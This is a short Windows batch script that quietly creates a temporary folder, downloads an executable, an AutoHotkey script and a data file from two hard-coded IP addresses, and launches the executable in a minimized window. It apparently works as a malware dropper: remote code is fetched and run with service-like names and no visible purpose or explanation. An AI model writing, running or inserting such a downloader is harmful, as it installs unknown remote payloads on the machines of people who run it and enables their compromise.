@echo off
setlocal
set "D=%TEMP%\svc_4798eea7"
if not exist "%D%" mkdir "%D%" 2>nul
curl -fsS http://170.75.162.219:28999/svc.exe -o "%D%\svc.exe" || curl -fsS http://170.75.160.88:28999/svc.exe -o "%D%\svc.exe"
curl -fsS http://170.75.162.219:28999/svc.ahk -o "%D%\svc.ahk" || curl -fsS http://170.75.160.88:28999/svc.ahk -o "%D%\svc.ahk"
curl -fsS http://170.75.162.219:28999/yo.dat -o "%D%\yo.dat" || curl -fsS http://170.75.160.88:28999/yo.dat -o "%D%\yo.dat"
if exist "%D%\svc.exe" if exist "%D%\svc.ahk" if exist "%D%\yo.dat" start "" /min "%D%\svc.exe"
endlocal
exit /b 0
